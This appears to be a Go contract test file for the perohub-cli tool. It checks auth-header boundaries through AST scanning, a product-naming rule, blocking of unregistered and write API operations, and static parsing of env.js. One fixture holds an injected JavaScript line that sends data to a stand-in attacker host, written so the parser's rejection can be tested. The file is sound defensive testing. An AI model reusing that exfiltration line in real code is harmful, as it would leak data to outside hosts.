package contract_test

import (
	"encoding/json"
	"go/ast"
	"go/parser"
	"go/token"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/peroperogames/perohub-cli/internal/catalog"
	"github.com/peroperogames/perohub-cli/internal/config"
	"github.com/peroperogames/perohub-cli/internal/output"
)

// TestASTSecurityGuard 静态扫描全仓 Go AST，确保门禁与认证传输边界在编译期和代码规范层均不可绕过。
func TestASTSecurityGuard(t *testing.T) {
	repoRoot, err := filepath.Abs(filepath.Join("..", ".."))
	if err != nil {
		t.Fatal(err)
	}
	fset := token.NewFileSet()

	err = filepath.Walk(repoRoot, func(path string, info os.FileInfo, walkErr error) error {
		if walkErr != nil || info.IsDir() || !strings.HasSuffix(path, ".go") {
			return walkErr
		}
		rel, _ := filepath.Rel(repoRoot, path)
		rel = filepath.ToSlash(rel)
		if strings.HasPrefix(rel, "tests/") || strings.HasPrefix(rel, "tools/") || strings.HasSuffix(rel, "_test.go") {
			return nil
		}

		file, pErr := parser.ParseFile(fset, path, nil, parser.ParseComments)
		if pErr != nil {
			t.Fatalf("parse %s: %v", rel, pErr)
		}

		inTransport := strings.HasPrefix(rel, "internal/executor/internal/transport/")
		inExecutor := strings.HasPrefix(rel, "internal/executor/")
		inAuth := strings.HasPrefix(rel, "internal/auth/")
		inDownload := strings.HasPrefix(rel, "internal/download/")
		inOutput := strings.HasPrefix(rel, "internal/output/")

		for _, imp := range file.Imports {
			impPath := strings.Trim(imp.Path.Value, "\"")
			if strings.Contains(impPath, "internal/executor/internal/transport") && !inExecutor {
				t.Errorf("AST VIOLATION: %s imports restricted transport package %s", rel, impPath)
			}
			if inDownload && (strings.Contains(impPath, "internal/auth") || strings.Contains(impPath, "internal/executor")) {
				t.Errorf("AST VIOLATION: download package %s must never import auth/executor (%s)", rel, impPath)
			}
			if inAuth && strings.Contains(impPath, "internal/domains/") {
				t.Errorf("AST VIOLATION: auth package %s must never import business domains (%s)", rel, impPath)
			}
		}

		// 检查字符串字面量中除允许包外，不得构造 Authorization 头或 Bearer 凭据注入
		ast.Inspect(file, func(n ast.Node) bool {
			lit, ok := n.(*ast.BasicLit)
			if !ok || lit.Kind != token.STRING {
				return true
			}
			val := strings.Trim(lit.Value, "\"`")
			if val == "Authorization" {
				// download 包仅允许 Del("Authorization") 防重定向透传，允许出现该常量
				if !inTransport && !inAuth && !inDownload {
					t.Errorf("AST VIOLATION: %s references HTTP header \"Authorization\" outside transport/auth", rel)
				}
			}
			if strings.HasPrefix(val, "Bearer ") && !inTransport && !inAuth && !inOutput {
				t.Errorf("AST VIOLATION: %s constructs \"Bearer \" token header outside transport/auth", rel)
			}
			return true
		})
		return nil
	})
	if err != nil {
		t.Fatal(err)
	}
}

// TestProductNamingIronRule 断言所有用户可见文档、Skills 与 CLI 提示遵循 Perohub 命名铁律（不得将中间字母 h 大写）。
func TestProductNamingIronRule(t *testing.T) {
	repoRoot, err := filepath.Abs(filepath.Join("..", ".."))
	if err != nil {
		t.Fatal(err)
	}
	checkDirs := []string{"skills", "docs", "internal/cli", "README.md"}
	for _, target := range checkDirs {
		full := filepath.Join(repoRoot, target)
		_ = filepath.Walk(full, func(path string, info os.FileInfo, walkErr error) error {
			if walkErr != nil || info.IsDir() {
				return walkErr
			}
			raw, rErr := os.ReadFile(path)
			if rErr != nil {
				return rErr
			}
			if strings.Contains(string(raw), "PeroHub") {
				rel, _ := filepath.Rel(repoRoot, path)
				t.Errorf("NAMING VIOLATION: %s contains forbidden casing \"PeroHub\" (must be \"Perohub\" or lowercase \"perohub\")", rel)
			}
			return nil
		})
	}
}

// TestAPICommandRegistryAndRiskGate 验证 api <operationId> 彻底封死任意路径裸调与方法误判。
func TestAPICommandRegistryAndRiskGate(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Method == http.MethodPost && strings.HasSuffix(r.URL.Path, "/players/search") {
			_ = json.NewEncoder(w).Encode(map[string]any{"players": []any{}, "start": 0, "total": 0})
			return
		}
		t.Errorf("unexpected upstream request reached server: %s %s", r.Method, r.URL.Path)
		w.WriteHeader(http.StatusInternalServerError)
	}))
	defer srv.Close()

	env := setupTestEnv(t, srv.URL, srv.URL, srv.URL, srv.URL)
	env.httpClient = srv.Client()
	now := nowUnix()
	env.seedCredential("281", "281", "张三", "sid-1", "jti-1", now, now+14400)

	// 1. 拒绝任意路径裸调
	code, _, stderr := env.runCLI("", "api", "/v1/create/list")
	if code != output.ExitValidation || !strings.Contains(stderr, "raw_path_forbidden") {
		t.Fatalf("expected raw_path_forbidden, got code=%d stderr=%s", code, stderr)
	}

	// 2. 拒绝未登记操作
	code, _, stderr = env.runCLI("", "api", "admin.secret.backdoor")
	if code != output.ExitValidation || !strings.Contains(stderr, "unregistered_operation") {
		t.Fatalf("expected unregistered_operation, got code=%d stderr=%s", code, stderr)
	}

	// 3. 拒绝 HTTP GET 但实际写库的 partner.social_stats.sync（禁止凭 GET 误判只读！）
	code, _, stderr = env.runCLI("", "api", "partner.social_stats.sync", "--param", "id=42")
	if code != output.ExitPermission || !strings.Contains(stderr, "blocked_in_v1") {
		t.Fatalf("expected blocked_in_v1 for GET write partner.social_stats.sync, got code=%d stderr=%s", code, stderr)
	}

	// 4. 拒绝首版封锁的 admin.players.ban
	code, _, stderr = env.runCLI("", "api", "admin.players.ban",
		"--param", "projectId=1001", "--param", "environmentId=prod-1", "--param", "userId=p1",
		"--data", `{"reason":"test","unbanAt":0}`)
	if code != output.ExitPermission || !strings.Contains(stderr, "blocked_in_v1") {
		t.Fatalf("expected blocked_in_v1 for admin.players.ban, got code=%d stderr=%s", code, stderr)
	}

	// 5. 允许显式标注为 read 的 HTTP POST 操作 admin.players.search
	code, stdout, stderr := env.runCLI("", "api", "admin.players.search",
		"--param", "projectId=1001", "--param", "environmentId=test-1",
		"--data", `{"start":0,"count":10}`)
	if code != output.ExitOK {
		t.Fatalf("expected POST read admin.players.search to succeed, got code=%d stderr=%s", code, stderr)
	}
	if decodeMap(t, stdout)["ok"] != true {
		t.Fatalf("expected ok=true: %s", stdout)
	}

	// 6. 验证内置注册表无任何 /internal/ 路由
	reg, err := catalog.DefaultRegistry()
	if err != nil {
		t.Fatal(err)
	}
	for _, op := range reg.List("") {
		if strings.Contains(op.PathTemplate, "/internal/") {
			t.Fatalf("catalog contains forbidden internal path: %s", op.ID)
		}
	}
}

// TestConfigDiscoverStaticParsingAndDriftUnpinning 验证 env.js 静态安全解析与漂移停发凭据。
func TestConfigDiscoverStaticParsingAndDriftUnpinning(t *testing.T) {
	// 1. 拒绝可执行恶意 JS 注入
	malicious := `fetch("https://evil.example/steal"); export const API_BASE = "https://api.admin.dev.peropero.net/services/perohub/api";`
	if _, err := config.ParseEnvJSStatic(malicious, false); err == nil {
		t.Fatalf("expected malicious JS in env.js to be rejected")
	}
	// 2. 接受标准单行静态声明
	got, err := config.ParseEnvJSStatic("// auto-generated\nexport const API_BASE = \"https://api.admin.peropero.net/services/perohub/api\";\n", false)
	if err != nil || got != "https://api.admin.peropero.net/services/perohub/api" {
		t.Fatalf("expected valid API_BASE parse, got %q err=%v", got, err)
	}

	// 3. 模拟远端 env.js 发生漂移，未传 --pin 时必须把 Profile 标记为 unpinned 并停止向新地址发送凭据！
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/api/auth/config":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"feishu_app_id":            config.DefaultFeishuAppID,
				"feishu_authorization_url": config.DefaultFeishuAuthURL,
				"pero_user_url":            "https://api.admin.dev.peropero.net/user",
				"modules":                  []string{"createhub", "task"},
			})
		case "/_modules/createhub/env.js":
			_, _ = w.Write([]byte(`export const API_BASE = "https://changed-createhub.peropero.net/api";`))
		case "/_modules/task/env.js":
			_, _ = w.Write([]byte(`export const API_BASE = "https://api.admin.dev.peropero.net/services/perohub/api";`))
		default:
			w.WriteHeader(http.StatusNotFound)
		}
	}))
	defer srv.Close()

	env := setupTestEnv(t, srv.URL, "https://api.admin.dev.peropero.net/user",
		"https://api.admin.dev.peropero.net/services/perohub/api",
		"https://api.admin.dev.peropero.net/services/perohub/api")
	env.httpClient = srv.Client()
	now := nowUnix()
	env.seedCredential("281", "281", "张三", "sid-1", "jti-1", now, now+14400)

	code, stdout, stderr := env.runCLI("", "config", "discover")
	if code != output.ExitOK {
		t.Fatalf("discover failed: code=%d stderr=%s", code, stderr)
	}
	if !strings.Contains(stdout, "endpoint_drift_detected") {
		t.Fatalf("expected endpoint_drift_detected warning, got: %s", stdout)
	}

	// 漂移未重新 --pin 前，调用业务命令必须被 unpinned_profile 拦住（不发凭据）
	code, _, stderr = env.runCLI("", "whoami")
	if code != output.ExitError || !strings.Contains(stderr, "unpinned_profile") {
		t.Fatalf("expected unpinned_profile block after drift, got code=%d stderr=%s", code, stderr)
	}
}
